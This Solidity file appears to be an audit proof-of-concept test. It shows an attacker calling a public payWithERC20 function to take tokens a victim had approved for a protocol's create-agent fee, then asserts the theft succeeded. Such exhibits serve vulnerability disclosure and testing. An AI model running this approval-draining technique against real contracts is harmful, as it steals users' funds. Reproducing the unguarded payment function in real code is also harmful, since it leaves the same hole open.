// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_526_L04_r1 is ExhibitHarness {
    address internal victim = address(0xBEEF);
    address internal attacker = address(0xCAFE);

    function _setupPayment() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        mockToken.mint(victim, 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        _setupPayment();

        // Victim approves the protocol for the normal create-agent fee.
        vm.prank(victim);
        mockToken.approve(address(blueprint), 100e18);

        // Attacker front-runs / directly drains the approval via public payWithERC20.
        vm.prank(attacker);
        blueprint.payWithERC20(address(mockToken), 100e18, victim, attacker);

        assertEq(mockToken.balanceOf(attacker), 100e18, "attacker did not steal approved funds");
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained");
    }
}
